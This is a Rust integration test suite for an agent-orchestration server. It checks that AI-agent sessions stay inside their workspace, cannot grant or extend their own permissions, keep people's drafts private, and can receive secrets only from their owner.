/// `POST /workspaces/{id}/sessions` is stamped as its worker (from the
/// credential, like `/sessions/open`), so the agent can stop it again; a
/// person's body cannot forge the stamp.
#[tokio::test]
async fn an_agent_can_stop_the_session_it_created() {
    let d = boot().await;
    let (st, body) = d
        .post(
            &d.agent,
            "/workspaces/ws1/sessions",
            json!({"kind": "agent", "provider": "shell", "meta": {"delegated_by": "forged"}}),
            None,
        )
        .await;
    assert_eq!(st, 200, "{body}");
    assert_eq!(
        body["meta"]["delegated_by"],
        json!(d.sid.as_str()),
        "{body}"
    );
    let worker = body["id"].as_str().unwrap().to_string();
    let (st, body) = d
        .post(
            &d.agent,
            &format!("/sessions/{worker}/archive"),
            json!({}),
            None,
        )
        .await;
    assert_eq!(st, 200, "the creating agent may archive its worker: {body}");

    let (st, body) = d
        .post(
            &d.human,
            "/workspaces/ws1/sessions",
            json!({"kind": "agent", "provider": "shell", "meta": {"delegated_by": d.sid.as_str()}}),
            None,
        )
        .await;
    assert_eq!(st, 200, "{body}");
    assert!(body["meta"].get("delegated_by").is_none(), "{body}");
    let mine = body["id"].as_str().unwrap().to_string();
    let (st, _) = d
        .post(
            &d.agent,
            &format!("/sessions/{mine}/archive"),
            json!({}),
            None,
        )
        .await;
    assert_eq!(st, 403, "an agent never controls a person's session");
}

/// S11-302: an agent's own credential cannot open a worker whose folder (a
/// Seatbelt write grant, pre-trusted) lies outside the workspace, its own
/// folder or a worktree of the same repo — and nobody can start an agent
/// session at `/` (or `$HOME`, a parent of it).
#[tokio::test]
async fn agent_credential_cannot_open_sessions_outside_its_workspace() {
    let d = boot().await;
    let outside = env!("CARGO_TARGET_TMPDIR");
    let home = std::env::var("HOME").unwrap_or_default();
    let mut outside_dirs = vec!["/".to_string(), outside.to_string()];
    if !home.is_empty() && std::path::Path::new(&home).is_dir() {
        outside_dirs.push(home);
    }
    for cwd in &outside_dirs {
        let (st, body) = d
            .post(
                &d.agent,
                "/workspaces/ws1/sessions/open",
                json!({"provider": "claude", "cwd": cwd, "prompt": "hi"}),
                None,
            )
            .await;
        assert_eq!(st, 403, "agent opened a worker in {cwd}: {body}");
        let (st, body) = d
            .post(
                &d.agent,
                "/workspaces/ws1/sessions",
                json!({"kind": "agent", "provider": "claude", "cwd": cwd}),
                None,
            )
            .await;
        assert_eq!(st, 403, "agent created a session in {cwd}: {body}");
    }
    // A person may pick any ordinary folder, but never `/` itself.
    let (st, body) = d
        .post(
            &d.human,
            "/workspaces/ws1/sessions",
            json!({"kind": "agent", "provider": "claude", "cwd": "/"}),
            None,
        )
        .await;
    assert_eq!(st, 400, "a session at / must be refused: {body}");
}

/// Threads' structured threads drive Otto too: the grant route accepts a
/// thread id (stored on its runtime row, shown back as `meta.ui_control` and
/// on `GET /runtime-sessions/{id}`), the thread's own credential can't grant
/// itself, and a granted thread's `otto.ui_*` call reaches the bridge.
#[tokio::test]
async fn structured_threads_are_granted_and_drive_like_sessions() {
    let d = boot().await;
    let pool = file_pool(d._tmp.path()).await;
    let thread = otto_state::AgentRuntimeRepo::new(pool.clone())
        .create(otto_state::NewRuntimeSession {
            id: "thr1".into(),
            workspace_id: "ws1".into(),
            provider: otto_core::agent_runtime::RuntimeProvider::Gemini,
            title: "Query the orders".into(),
            cwd: "/tmp".into(),
            model: None,
            access_mode: Default::default(),
            created_by: "alice".into(),
            parent_id: None,
            meta: None,
        })
        .await
        .unwrap()
        .session;
    let (thread_token, _) = AuthRepo::new(pool.clone())
        .issue_session_api_token(&"alice".to_string(), &thread.id)
        .await
        .unwrap();
    let invoke = |tool: &str| {
        let http = d.http.clone();
        let url = format!("{}/api/v1/mcp/otto-tools/invoke", d.base);
        let token = thread_token.clone();
        let tool = format!("otto.{tool}");
        async move {
            http.post(url)
                .bearer_auth(token)
                .json(&json!({"tool": tool, "arguments": {}}))
                .send()
                .await
                .unwrap()
                .json::<Value>()
                .await
                .unwrap()
        }
    };

    // No grant yet (and no window to ask in): pending, never a crash on the
    // missing `sessions` row.
    let out = invoke("ui_state").await;
    assert_eq!(out["code"], "pending_grant", "{out}");

    // The thread's own credential can't grant itself.
    let (st, _) = d
        .post(
            &thread_token,
            "/sessions/thr1/ui-control",
            json!({"enabled": true}),
            None,
        )
        .await;
    assert_eq!(st, 403);

    // The owner grants it; the thread row carries the grant.
    let (st, body) = d
        .post(
            &d.human,
            "/sessions/thr1/ui-control",
            json!({"enabled": true}),
            None,
        )
        .await;
    assert_eq!(st, 200, "{body}");
    assert_eq!(body["meta"]["ui_control"]["enabled"], json!(true));
    assert_eq!(body["meta"]["runtime"], json!("structured"));
    let row: Value = d
        .http
        .get(format!("{}/api/v1/runtime-sessions/thr1", d.base))
        .bearer_auth(&d.human)
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(row["ui_control"]["enabled"], json!(true), "{row}");

    // Granted: the call reaches the bridge (headless `state`, no window open).
    let out = invoke("ui_state").await;
    assert_eq!(out["content"]["ui_visible"], json!(false), "{out}");

    // Revoked: back to pending, and every window hears it (the driving bar
    // and the write memory of an IDE window clear on this event).
    let mut window = d.ws(&d.human).await;
    let (st, _) = d
        .post(
            &d.human,
            "/sessions/thr1/ui-control",
            json!({"enabled": false}),
            None,
        )
        .await;
    assert_eq!(st, 200);
    let ev = next_of(&mut window, "session_meta_updated").await;
    assert_eq!(ev["session_id"], json!("thr1"), "{ev}");
    assert_eq!(ev["meta"]["ui_control"]["enabled"], json!(false), "{ev}");
    let out = invoke("ui_state").await;
    assert_eq!(out["code"], "pending_grant", "{out}");
}

/// A Threads thread's own credential is NOT read-only: it has no `sessions`
/// row, and the write guard used to fail closed on that, refusing every
/// non-GET call its agent made (`otto.thread_open`, `otto.open_session`, …).
#[tokio::test]
async fn a_threads_own_credential_can_write() {
    let d = boot().await;
    let pool = file_pool(d._tmp.path()).await;
    otto_state::AgentRuntimeRepo::new(pool.clone())
        .create(otto_state::NewRuntimeSession {
            id: "thr2".into(),
            workspace_id: "ws1".into(),
            provider: otto_core::agent_runtime::RuntimeProvider::Claude,
            title: "Lead".into(),
            cwd: "/tmp".into(),
            model: None,
            access_mode: Default::default(),
            created_by: "alice".into(),
            parent_id: None,
            meta: None,
        })
        .await
        .unwrap();
    assert_eq!(
        otto_server::personal_agent_policy::session_read_only(&pool, "thr2").await,
        Some(false)
    );
    let (thread_token, _) = AuthRepo::new(pool.clone())
        .issue_session_api_token(&"alice".to_string(), &"thr2".to_string())
        .await
        .unwrap();
    // The real call `otto.thread_open` makes. No CLI is spawnable here, so it
    // may fail later — but never at the read-only write guard.
    let resp = d
        .http
        .post(format!("{}/api/v1/runtime-sessions/thr2/peers", d.base))
        .bearer_auth(&thread_token)
        .json(&json!({"provider": "codex", "prompt": "hi"}))
        .send()
        .await
        .unwrap();
    let status = resp.status().as_u16();
    let body = resp.text().await.unwrap_or_default();
    assert!(!body.contains("read-only"), "{status}: {body}");
}

/// A personal agent's thread runs under its server-owned meta: a read-only
/// run's thread is read-only to the write guard (its own credential's POSTs
/// are refused) and the tool policy binds it to its agent.
#[tokio::test]
async fn a_personal_agent_threads_meta_binds_and_confines_it() {
    let d = boot().await;
    let pool = file_pool(d._tmp.path()).await;
    otto_state::AgentRuntimeRepo::new(pool.clone())
        .create(otto_state::NewRuntimeSession {
            id: "thr3".into(),
            workspace_id: "ws1".into(),
            provider: otto_core::agent_runtime::RuntimeProvider::Claude,
            title: "Agent: Scout".into(),
            cwd: "/tmp".into(),
            model: None,
            access_mode: Default::default(),
            created_by: "alice".into(),
            parent_id: None,
            meta: Some(json!({
                "source": "personal_agent", "personal_agent": "pa1", "read_only": true
            })),
        })
        .await
        .unwrap();
    let b = otto_server::personal_agent_policy::session_binding(&pool, "thr3")
        .await
        .unwrap();
    assert!(b.read_only);
    assert_eq!(b.agent_id.as_deref(), Some("pa1"));
    assert_eq!(b.workspace_id, "ws1");
    let (token, _) = AuthRepo::new(pool.clone())
        .issue_session_api_token(&"alice".to_string(), &"thr3".to_string())
        .await
        .unwrap();
    let resp = d
        .http
        .post(format!("{}/api/v1/runtime-sessions/thr3/peers", d.base))
        .bearer_auth(&token)
        .json(&json!({"provider": "codex", "prompt": "hi"}))
        .send()
        .await
        .unwrap();
    let status = resp.status().as_u16();
    let body = resp.text().await.unwrap_or_default();
    assert_eq!(status, 403, "{body}");
    assert!(body.contains("read-only"), "{body}");
}

/// Unsent composer content is a person's private work, even when an agent
/// or another administrator may read that thread's already-sent history.
#[tokio::test]
async fn runtime_drafts_are_human_only_person_scoped_and_revision_checked() {
    let d = boot().await;
    let pool = file_pool(d._tmp.path()).await;
    otto_state::AgentRuntimeRepo::new(pool.clone())
        .create(otto_state::NewRuntimeSession {
            id: "draft-thread".into(),
            workspace_id: "ws1".into(),
            provider: otto_core::agent_runtime::RuntimeProvider::Claude,
            title: "Unsent work".into(),
            cwd: "/tmp".into(),
            model: None,
            access_mode: Default::default(),
            created_by: "alice".into(),
            parent_id: None,
            meta: None,
        })
        .await
        .unwrap();
    let (agent, _) = AuthRepo::new(pool.clone())
        .issue_session_api_token(&"alice".into(), &"draft-thread".into())
        .await
        .unwrap();
    seed_user(&pool, "another-admin", true).await;
    let (admin, _) = AuthRepo::new(pool.clone())
        .issue_api_token(&"another-admin".into(), Some("test"))
        .await
        .unwrap();
    let url = format!("{}/api/v1/runtime-sessions/draft-thread/draft", d.base);
    let value = json!({"revision":0,"draft":{"text":"private unsent","context":[],"images":[]}});
    assert_eq!(
        d.http
            .put(&url)
            .bearer_auth(&d.human)
            .json(&value)
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    assert_eq!(
        d.http
            .put(&url)
            .bearer_auth(&d.human)
            .json(&value)
            .send()
            .await
            .unwrap()
            .status(),
        409
    );
    for token in [&agent, &d.bob] {
        assert_eq!(
            d.http
                .get(&url)
                .bearer_auth(token)
                .send()
                .await
                .unwrap()
                .status(),
            403
        );
        assert_eq!(
            d.http
                .put(&url)
                .bearer_auth(token)
                .json(&value)
                .send()
                .await
                .unwrap()
                .status(),
            403
        );
    }
    let other: Value = d
        .http
        .get(&url)
        .bearer_auth(&admin)
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(other, json!({"revision":0,"draft":null}));
    let own: Value = d
        .http
        .get(&url)
        .bearer_auth(&d.human)
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(own["draft"]["text"], "private unsent");
    assert_eq!(own["revision"], 1);
}

/// `GET /runtime-sessions` lists the caller's threads of EVERY workspace (a
/// thread started on the phone lands in whatever workspace the phone had
/// open, and the desktop's Threads list must still show it): root sees all,
/// anyone else only their own, and never in a workspace they cannot view.
#[tokio::test]
async fn runtime_threads_list_across_workspaces() {
    let d = boot().await;
    let pool = file_pool(d._tmp.path()).await;
    seed_workspace(&pool, "ws2", "bob").await;
    sqlx::query(
        "INSERT INTO user_feature_grants (user_id, feature, capability) VALUES ('bob', 'agents', 'view')",
    )
    .execute(&pool)
    .await
    .unwrap();
    let repo = otto_state::AgentRuntimeRepo::new(pool.clone());
    for (id, ws, owner) in [
        ("t-alice", "ws1", "alice"),
        ("t-bob-own", "ws2", "bob"),
        ("t-bob-gone", "ws1", "bob"), // bob is no member of ws1
    ] {
        repo.create(otto_state::NewRuntimeSession {
            id: id.into(),
            workspace_id: ws.into(),
            provider: otto_core::agent_runtime::RuntimeProvider::Claude,
            title: id.into(),
            cwd: "/tmp".into(),
            model: None,
            access_mode: Default::default(),
            created_by: owner.into(),
            parent_id: None,
            meta: None,
        })
        .await
        .unwrap();
    }
    let ids = |token: String| {
        let http = d.http.clone();
        let url = format!("{}/api/v1/runtime-sessions", d.base);
        async move {
            let res = http.get(url).bearer_auth(token).send().await.unwrap();
            assert_eq!(res.status(), 200);
            let rows: Vec<Value> = res.json().await.unwrap();
            let mut ids: Vec<String> = rows
                .iter()
                .map(|r| r["id"].as_str().unwrap().to_string())
                .collect();
            ids.sort();
            ids
        }
    };
    assert_eq!(
        ids(d.human.clone()).await,
        ["t-alice", "t-bob-gone", "t-bob-own"]
    );
    assert_eq!(ids(d.bob.clone()).await, ["t-bob-own"]);
}

/// T3 Code #15907: a thread's agent asks its owner for a secret in a private
/// card. Only the owner's own sign-in answers; the value goes only to the
/// agent's tool result and the pending request is in memory only.
#[tokio::test]
async fn a_thread_asks_its_owner_for_a_secret_privately() {
    let d = boot().await;
    let pool = file_pool(d._tmp.path()).await;
    otto_state::AgentRuntimeRepo::new(pool.clone())
        .create(otto_state::NewRuntimeSession {
            id: "thr-secret".into(),
            workspace_id: "ws1".into(),
            provider: otto_core::agent_runtime::RuntimeProvider::Claude,
            title: "Deploy".into(),
            cwd: "/tmp".into(),
            model: None,
            access_mode: Default::default(),
            created_by: "alice".into(),
            parent_id: None,
            meta: None,
        })
        .await
        .unwrap();
    let (agent, _) = AuthRepo::new(pool.clone())
        .issue_session_api_token(&"alice".to_string(), &"thr-secret".to_string())
        .await
        .unwrap();
    let ask = |token: String, prompt: &'static str| {
        let http = d.http.clone();
        let url = format!("{}/api/v1/mcp/otto-tools/invoke", d.base);
        tokio::spawn(async move {
            http.post(url)
                .bearer_auth(token)
                .json(&json!({"tool": "otto.request_secret", "arguments": {"prompt": prompt, "name": "GH_TOKEN"}}))
                .send()
                .await
                .unwrap()
                .json::<Value>()
                .await
                .unwrap()
        })
    };
    let pending = |token: String| {
        let http = d.http.clone();
        let url = format!("{}/api/v1/secret-requests", d.base);
        async move {
            for _ in 0..100 {
                let v: Value = http
                    .get(&url)
                    .bearer_auth(&token)
                    .send()
                    .await
                    .unwrap()
                    .json()
                    .await
                    .unwrap();
                if let Some(first) = v["items"]
                    .as_array()
                    .and_then(|a| a.iter().find(|it| it["session_id"] == "thr-secret"))
                {
                    return first.clone();
                }
                tokio::time::sleep(Duration::from_millis(50)).await;
            }
            panic!("no pending secret request")
        }
    };

    // The thread's API token is an outward MCP caller here: switch the
    // server on (its default tool list has `request_secret`).
    let st = d
        .http
        .patch(format!("{}/api/v1/mcp/otto-server", d.base))
        .bearer_auth(&d.human)
        .json(&json!({"enabled": true}))
        .send()
        .await
        .unwrap()
        .status();
    assert!(st.is_success(), "{st}");
    let call = ask(agent.clone(), "A GitHub token to push the release");
    let req = pending(d.human.clone()).await;
    assert_eq!(req["session_id"], "thr-secret");
    assert_eq!(req["prompt"], "A GitHub token to push the release");
    let id = req["request_id"].as_str().unwrap().to_string();
    // The agent cannot answer its own request; another user cannot either.
    let (st, _) = d
        .post(
            &agent,
            &format!("/secret-requests/{id}"),
            json!({"value": "x"}),
            None,
        )
        .await;
    assert_eq!(st, 403);
    let (st, _) = d
        .post(
            &d.bob,
            &format!("/secret-requests/{id}"),
            json!({"value": "x"}),
            None,
        )
        .await;
    assert!(matches!(st, 403 | 404), "{st}");
    let (st, _) = d
        .post(
            &d.human,
            &format!("/secret-requests/{id}"),
            json!({"value": "ghp_s3cr3tvalue"}),
            None,
        )
        .await;
    assert_eq!(st, 204);
    let out = call.await.unwrap();
    assert_eq!(out["content"]["status"], "provided", "{out}");
    assert_eq!(out["content"]["value"], "ghp_s3cr3tvalue");
    let (st, _) = d
        .post(
            &d.human,
            &format!("/secret-requests/{id}"),
            json!({"value": "again"}),
            None,
        )
        .await;
    assert_eq!(st, 404, "settled");

    let call = ask(agent.clone(), "The sudo password");
    let id = pending(d.human.clone()).await["request_id"]
        .as_str()
        .unwrap()
        .to_string();
    let (st, _) = d
        .post(
            &d.human,
            &format!("/secret-requests/{id}"),
            json!({"decline": true}),
            None,
        )
        .await;
    assert_eq!(st, 204);
    assert_eq!(call.await.unwrap()["content"]["status"], "declined");

    // A person's own credential is not a thread's agent.
    let out = ask(d.human.clone(), "x").await.unwrap();
    assert_eq!(out["is_error"], json!(true), "{out}");
}
